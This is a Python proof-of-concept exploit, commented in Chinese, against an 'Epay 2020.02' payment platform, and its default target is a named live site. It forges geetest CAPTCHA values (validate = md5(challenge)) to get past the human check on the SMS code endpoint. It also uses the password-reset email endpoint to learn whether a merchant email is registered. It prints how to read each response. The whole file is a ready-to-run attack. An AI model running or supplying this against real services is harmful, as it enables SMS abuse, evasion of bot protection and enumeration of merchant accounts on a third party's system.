#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Epay 2020.02 geetest 离线回退绕过（validate=md5(challenge)）
用法: python3 epay_geetest_fallback_bypass.py https://pay.tuzifaka.net
"""
import hashlib
import sys

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://pay.tuzifaka.net").rstrip("/")
H = {
    "Referer": BASE + "/",
    "Origin": BASE,
    "X-Requested-With": "XMLHttpRequest",
}

s = requests.Session()
s.headers.update(H)

# 1) 进注册页取 csrf_token，同时让服务端下发 sec_defend / sec_defend_time
r = s.get(BASE + "/user/reg.php", timeout=20)
print("[*] reg.php", r.status_code, len(r.text), dict(s.cookies))
tok = ""
for key in ('name="csrf_token" value="', "csrf_token="):
    i = r.text.find(key)
    if i >= 0:
        j = i + len(key)
        tok = r.text[j:r.text.find('"', j) if key.endswith('"') else j + 32].strip()
        break
print("[*] csrf_token =", tok)


def send(act, extra_form, tag):
    url = f"{BASE}/user/ajax.php?act={act}"
    r = s.post(url, data=extra_form, timeout=20)
    print(f"[{tag}] {act} -> {r.status_code} {r.text[:200]}")
    return r.text


# 2) 对照组：不带 geetest 三元组
print("\n== 对照：无 geetest ==")
base_form = {"sendto": sys.argv[2] if len(sys.argv) > 2 else "13800000009"}
if tok:
    base_form["csrf_token"] = tok
send("sendcode", base_form, "CTRL")

# 3) 绕过组：validate = md5(challenge)，seccode = validate|jordan
C = "abcdef0123456789abcdef0123456789"
V = hashlib.md5(C.encode()).hexdigest()
print(f"\n[*] challenge={C}\n[*] validate =md5(challenge)={V}")
forge = dict(base_form)
forge.update({
    "geetest_challenge": C,
    "geetest_validate": V,
    "geetest_seccode": V + "|jordan",   # 魔改版可能是 |geetest 或空
})
send("sendcode", forge, "BYPASS")

# 4) 找密接口：商户邮箱存在性 oracle
mail_form = {"type": "2", "sendto": sys.argv[3] if len(sys.argv) > 3 else "nobody@example.com"}
mail_form.update(forge)
mail_form.pop("sendto", None)
mail_form["sendto"] = sys.argv[3] if len(sys.argv) > 3 else "nobody@example.com"
send("sendcode2", mail_form, "ORACLE")

print("""
判定：
  CTRL   含「验证失败，请重新验证」        → 人机校验确实生效
  BYPASS 变为「短信发送失败」/「发送成功」 → 校验已绕过，进入业务分支
  ORACLE 「该邮箱未找到注册商户」          → 该邮箱不是已注册商户
""")